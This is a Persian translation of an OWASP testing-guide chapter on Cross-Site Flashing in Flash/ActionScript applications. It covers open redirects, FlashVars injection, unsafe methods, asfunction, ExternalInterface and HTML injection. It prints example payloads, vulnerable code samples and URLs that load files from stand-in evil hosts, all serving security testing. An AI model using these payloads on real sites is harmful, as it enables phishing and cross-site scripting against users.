# آزمایش Cross-Site Flashing

*Testing for Cross Site Flashing*

|شناسه|
|---|
|WSTG-CLNT-08|

## خلاصه

ActionScript که بر پایهٔ ECMAScript است، زبان مورد استفاده در برنامه‌های Flash هنگام مواجهه با نیازهای تعاملی است. سه نسخه از زبان ActionScript وجود دارد. ActionScript 1.0 و ActionScript 2.0 بسیار شبیه‌اند و ActionScript 2.0 توسعه‌ای از ActionScript 1.0 است. ActionScript 3.0 که با Flash Player 9 معرفی شد، بازنویسی زبان برای پشتیبانی از طراحی شیءگرا است.

ActionScript، مثل هر زبان دیگری، الگوهای پیاده‌سازی‌ای دارد که ممکن است به مشکلات امنیتی منجر شوند. به‌ویژه، چون برنامه‌های Flash اغلب در مرورگرها جاسازی می‌شوند، آسیب‌پذیری‌هایی مثل اسکریپت‌نویسی بین‌سایتی مبتنی بر DOM (DOM XSS) ممکن است در برنامه‌های Flash معیوب وجود داشته باشند.

Cross-Site Flashing (XSF) آسیب‌پذیری‌ای است که اثری مشابه XSS دارد.

XSF وقتی رخ می‌دهد که سناریوهای زیر از دامنه‌های مختلف آغاز شوند:

- یک فیلم، فیلم دیگری را با توابع `loadMovie*` (یا هک‌های دیگر) بارگذاری می‌کند و به همان sandbox، یا بخشی از آن، دسترسی دارد.
- یک صفحه HTML با جاوااسکریپت به یک فیلم Adobe Flash فرمان می‌دهد؛ مثلاً با فراخوانی:
  - `GetVariable` برای دسترسی به اشیای عمومی و استاتیک Flash از جاوااسکریپت به‌صورت یک رشته.
  - `SetVariable` برای تنظیم یک شیء عمومی یا استاتیک Flash به یک مقدار رشته‌ای جدید با جاوااسکریپت.
- ارتباطات غیرمنتظره بین مرورگر و برنامهٔ SWF، که ممکن است به سرقت داده از برنامهٔ SWF منجر شود.

XSF ممکن است با وادار کردن یک فایل SWF آسیب‌پذیر به بارگذاری یک فایل Flash خارجی و مخرب اجرا شود. این حمله ممکن است به XSS یا تغییر رابط کاربری (GUI) برای فریب کاربر جهت وارد کردن اعتبارنامه‌ها در یک فرم Flash جعلی منجر شود. همچنین هنگام استفاده از متدهای `loadMovie*` و در صورت وجود تزریق HTML در Flash یا فایل‌های SWF خارجی، می‌توان از XSF بهره برد.

### تغییر مسیر باز

SWFها توانایی ناوبری مرورگر را دارند. اگر SWF مقصد را به‌عنوان FlashVar بگیرد، آن‌گاه SWF ممکن است به‌عنوان یک تغییرمسیر باز (Open Redirector) استفاده شود. تغییرمسیر باز هر تکه عملکرد وب‌سایتی روی یک وب‌سایت مورداعتماد است که مهاجم می‌تواند از آن برای هدایت کاربر نهایی به یک وب‌سایت مخرب استفاده کند. این‌ها معمولاً در حملات فیشینگ استفاده می‌شوند. مشابه اسکریپت‌نویسی بین‌سایتی، حمله شامل کلیک کاربر روی یک پیوند مخرب است.

در مورد Flash، URL مخرب ممکن است شبیه این باشد:

```text
http://trusted.example.org/trusted.swf?getURLValue=http://www.evil-spoofing-website.org/phishEndUsers.html
```

در مثال بالا، کاربر نهایی ممکن است ببیند URL با وب‌سایت مورداعتماد موردعلاقه‌اش شروع می‌شود و روی آن کلیک کند. پیوند SWF مورداعتماد را بارگذاری می‌کند که `getURLValue` را می‌گیرد و به یک فراخوانی ناوبری مرورگر ActionScript می‌دهد:

```actionscript
getURL(_root.getURLValue,"_self");
```

این کار مرورگر را به URL مخرب ارائه‌شده توسط مهاجم هدایت می‌کند. در این نقطه، مهاجم فیشینگ با موفقیت از اعتماد کاربر به `trusted.example.org` سوءاستفاده کرده و او را به بازدید از وب‌سایت مخرب فریب داده است. از آنجا می‌تواند حملهٔ روز صفر (0-day) اجرا کند، ظاهر وب‌سایت اصلی را جعل کند یا هر نوع حملهٔ دیگری انجام دهد. به این ترتیب، فایل‌های SWF ممکن است ناخواسته در وب‌سایت به‌عنوان تغییرمسیر باز عمل کنند.

توسعه‌دهندگان باید از دریافت URLهای کامل به‌عنوان FlashVar خودداری کنند. اگر قصد دارند کاربر را فقط درون وب‌سایت خودشان هدایت کنند، باید از URLهای نسبی استفاده کنند یا تأیید نمایند که URL با دامنه و پروتکل مورداعتماد شروع می‌شود.

### حملات و نسخهٔ Flash Player

از مه 2007، سه نسخهٔ جدید Flash Player توسط Adobe منتشر شد. هر نسخهٔ جدید، برخی از حملات شرح‌داده‌شده قبلی را محدود می‌کند.

| Player Version | `asfunction` | ExternalInterface | GetURL | HTML Injection |
|----------------|--------------|-------------------|--------|----------------|
| v9.0 r47/48    | Yes | Yes | Yes | Yes |
| v9.0 r115      | No | Yes | Yes | Yes |
| v9.0 r124      | No | Yes | Yes | Partially |

## اهداف آزمایش

- از هم گشایی (Decompile) و تحلیل کد برنامه.
- ارزیابی ورودی‌های سینک و استفاده از روش‌های ناامن.

## روش انجام آزمایش

از اولین انتشار [آزمایش برنامه‌های Flash](http://www.wisec.it/en/Docs/flash_App_testing_Owasp07.pdf)، نسخه‌های جدید Flash Player برای کاهش برخی از حملاتی که شرح داده خواهند شد، منتشر شدند. با این حال، برخی مشکلات همچنان قابل بهره‌برداری‌اند، چون نتیجهٔ شیوه‌های برنامه‌نویسی ناامن‌اند.

### از هم گشایی (Decompilation)

چون فایل‌های SWF توسط یک ماشین مجازی جاسازی‌شده در خود پلیر تفسیر می‌شوند، آن‌ها بالقوه قابل از هم گشایی و تحلیل‌اند. شناخته‌شده‌ترین و رایگان‌ترین دی‌کامپایلر ActionScript 2.0، flare است.

برای از هم گشایی یک فایل SWF با flare فقط بنویسید:

`$ flare hello.swf`

این یک فایل جدید به نام hello.flr می‌سازد.

از هم گشایی به آزمایش‌کنندگان کمک می‌کند، چون امکان آزمایش جعبه‌سفید برنامه‌های Flash را فراهم می‌سازد. با یک جست‌وجوی سریع در وب می‌توانید دی‌اسمبلرها و ابزارهای امنیتی متنوعی برای Flash پیدا کنید.

### متغیرهای تعریف‌نشده و FlashVars

FlashVars متغیرهایی هستند که توسعه‌دهندهٔ SWF قصد داشت از صفحه وب دریافت کند. FlashVars معمولاً از تگ Object یا Embed درون HTML پاس داده می‌شوند. مثلاً:

```html
<object width="550" height="400" classid="clsid:D27CDB6E-AE6D-11cf-96B8-444553540000"
codebase="http://download.macromedia.com/pub/shockwave/cabs/flash/swflash.cab#version=9,0,124,0">
    <param name="movie" value="somefilename.swf">
    <param name="FlashVars" value="var1=val1&var2=val2">
    <embed src="somefilename.swf" width="550" height="400" FlashVars="var1=val1&var2=val2">
</embed>
</object>
```

FlashVars را می‌توان از URL هم مقداردهی کرد:

`http://www.example.org/somefilename.swf?var1=val1&var2=val2`

در ActionScript 3.0، توسعه‌دهنده باید مقادیر FlashVar را صراحتاً به متغیرهای محلی نسبت دهد. معمولاً این‌طور به نظر می‌رسد:

```actionscript
var paramObj:Object = LoaderInfo(this.root.loaderInfo).parameters;
var var1:String = String(paramObj["var1"]);
var var2:String = String(paramObj["var2"]);
```

در ActionScript 2.0، هر متغیر سراسری مقداردهی‌نشده فرض می‌شود یک FlashVar است. متغیرهای سراسری آن‌هایی هستند که با `_root`، `_global` یا `_level0` پیشوند دارند. این یعنی اگر ویژگی‌ای مثل `_root.varname` در سراسر جریان کد تعریف‌نشده باشد، ممکن است با پارامترهای URL بازنویسی شود:

`http://victim/file.swf?varname=value`

صرف‌نظر از این‌که با ActionScript 2.0 کار می‌کنید یا ActionScript 3.0، متغیرهای FlashVars می‌توانند بردار حمله باشند. بیایید به نمونه‌ای از کد آسیب‌پذیر ActionScript 2.0 نگاهی بیندازیم:

مثال:

```actionscript
movieClip 328 __Packages.Locale {

#initclip
    if (!_global.Locale) {
    var v1 = function (on_load) {
        var v5 = new XML();
        var v6 = this;
        v5.onLoad = function (success) {
        if (success) {
            trace('Locale loaded xml');
            var v3 = this.xliff.file.body.$trans_unit;
            var v2 = 0;
            while (v2 < v3.length) {
            Locale.strings[v3[v2]._resname] = v3[v2].source.__text;
            ++v2;
            }
            on_load();
        } else {}
        };
        if (_root.language != undefined) {
        Locale.DEFAULT_LANG = _root.language;
        }
        v5.load(Locale.DEFAULT_LANG + '/player_' +
                            Locale.DEFAULT_LANG + '.xml');
    };
```

کد بالا را می‌توان با درخواست این مورد مورد حمله قرار داد:

`http://victim/file.swf?language=http://evil.example.org/malicious.xml?`

### روش‌های ناامن

وقتی یک نقطهٔ ورود شناسایی شد، داده‌ای که نمایانگر آن است می‌تواند توسط روش‌های ناامن استفاده شود. اگر داده فیلتر یا اعتبارسنجی نشده باشد، می‌تواند به برخی آسیب‌پذیری‌ها منجر شود.

روش‌های ناامن از نسخهٔ r47 عبارت‌اند از:

- `loadVariables()`
- `loadMovie()`
- `getURL()`
- `loadMovie()`
- `loadMovieNum()`
- `FScrollPane.loadScrollContent()`
- `LoadVars.load`
- `LoadVars.send`
- `XML.load ( 'url' )`
- `LoadVars.load ( 'url' )`
- `Sound.loadSound( 'url' , isStreaming );`
- `NetStream.play( 'url' );`
- `flash.external.ExternalInterface.call(_root.callback)`
- `htmlText`

### بهره‌برداری با XSS بازتابی

فایل swf باید روی میزبان قربانی میزبانی شود و باید از تکنیک‌های XSS بازتابی بهره برد. مهاجم مرورگر را وادار می‌کند یک فایل swf خالص را مستقیماً در نوار نشانی بارگذاری کند (از طریق تغییر مسیر یا مهندسی اجتماعی)، یا آن را با یک iframe از یک صفحهٔ مخرب فراخوانی نماید:

```html
<iframe src='http://victim/path/to/file.swf'></iframe>
```

در این وضعیت، مرورگر به‌صورت خودکار یک صفحهٔ HTML می‌سازد گویی توسط میزبان قربانی میزبانی شده است.

### GetURL (AS2) / NavigateToURL (AS3)

تابع GetURL در ActionScript 2.0 و NavigateToURL در ActionScript 3.0 به فیلم اجازه می‌دهد یک URI را در پنجرهٔ مرورگر بارگذاری کند. اگر یک متغیر تعریف‌نشده به‌عنوان آرگومان اول برای getURL استفاده شود:

`getURL(_root.URI,'_targetFrame');`

یا اگر یک FlashVar به‌عنوان پارامتری استفاده شود که به تابع navigateToURL پاس داده می‌شود:

```actionscript
var request:URLRequest = new URLRequest(FlashVarSuppliedURL);
navigateToURL(request);
```

آن‌گاه این یعنی ممکن است با درخواست این مورد، جاوااسکریپت را در همان دامنه‌ای که فیلم میزبانی می‌شود فراخوانی کرد:

`http://victim/file.swf?URI=javascript:evilcode`

`getURL('javascript:evilcode','_self');`

همین کار وقتی ممکن است که فقط بخشی از `getURL` از طریق تزریق DOM با تزریق جاوااسکریپت Flash کنترل شود:

```js
getUrl('javascript:function('+_root.arg+')')
```

### استفاده از `asfunction`

می‌توانید از پروتکل خاص `asfunction` استفاده کنید تا پیوند به‌جای باز کردن یک URL، یک تابع ActionScript را در یک فایل SWF اجرا کند. تا انتشار Flash Player 9 r48، از `asfunction` می‌شد در هر روشی که یک URL به‌عنوان آرگومان دارد استفاده کرد. پس از آن انتشار، `asfunction` به استفاده درون یک TextField از نوع HTML محدود شد.

این یعنی یک آزمایش‌کننده می‌تواند تلاش کند این را تزریق کند:

```actionscript
asfunction:getURL,javascript:evilcode
```

در هر روش ناامن، مثل:

```actionscript
loadMovie(_root.URL)
```

با درخواست این مورد:

`http://victim/file.swf?URL=asfunction:getURL,javascript:evilcode`

### ExternalInterface

`ExternalInterface.call` یک متد استاتیک است که توسط Adobe برای بهبود تعامل میان پلیر و مرورگر در هر دو نسخهٔ ActionScript 2.0 و ActionScript 3.0 معرفی شده است.

از دیدگاه امنیتی، زمانی که بخشی از آرگومان آن قابل کنترل باشد، می‌توان از آن سوءاستفاده کرد:

```actionscript
flash.external.ExternalInterface.call(_root.callback);
```

الگوی حمله برای این نوع نقص ممکن است چیزی مثل زیر باشد:

```js
eval(evilcode)
```

چون جاوااسکریپت داخلی که توسط مرورگر اجرا می‌شود چیزی مشابه این خواهد بود:

```js
eval('try { __flash__toXML('+__root.callback+') ; } catch (e) { "<undefined/>"; }')
```

### تزریق HTML

اشیای TextField می‌توانند با تنظیم این مورد، HTML حداقلی را نمایش دهند:

```actionscript
tf.html = true
tf.htmlText = '<tag>text</tag>'
```

بنابراین اگر آزمایش‌کننده بتواند بخشی از متن را کنترل کند، می‌تواند یک تگ `<a>` یا یک تگ تصویر تزریق کرده و رابط کاربری را تغییر دهد یا حملهٔ XSS روی مرورگر اجرا کند.

برخی مثال‌های حمله با تگ `<a>`:

- XSS مستقیم: `<a href='javascript:alert(123)'>`
- فراخوانی یک تابع: `<a href='asfunction:function,arg'>`
- فراخوانی توابع عمومی SWF: `<a href='asfunction:_root.obj.function, arg'>`
- فراخوانی استاتیک نیتیو به‌عنوان تابع: `<a href='asfunction:System.Security.allowDomain,evilhost'>`

یک تگ تصویر را هم می‌توان به کار برد:

```html
<img src='http://evil/evil.swf'>
```

در این مثال، `.swf` برای دور زدن فیلتر داخلی Flash Player لازم است:

```html
<img src='javascript:evilcode//.swf'>
```

از انتشار Flash Player 9.0.124.0، XSS دیگر قابل بهره‌برداری نیست، اما تغییر GUI همچنان ممکن است.

ابزارهای زیر ممکن است در کار با SWF مفید باشند:

- [Adobe SWF Investigator](https://labs.adobe.com/technologies/swfinvestigator/)
- [OWASP SWFIntruder](https://wiki.owasp.org/index.php/Category:SWFIntruder)
- [Decompiler – Flare](http://www.nowrap.de/flare.html)
- [Disassembler – Flasm](http://flasm.sourceforge.net/)
- [Swfmill – Convert Swf to XML and vice versa](https://www.swfmill.org/)
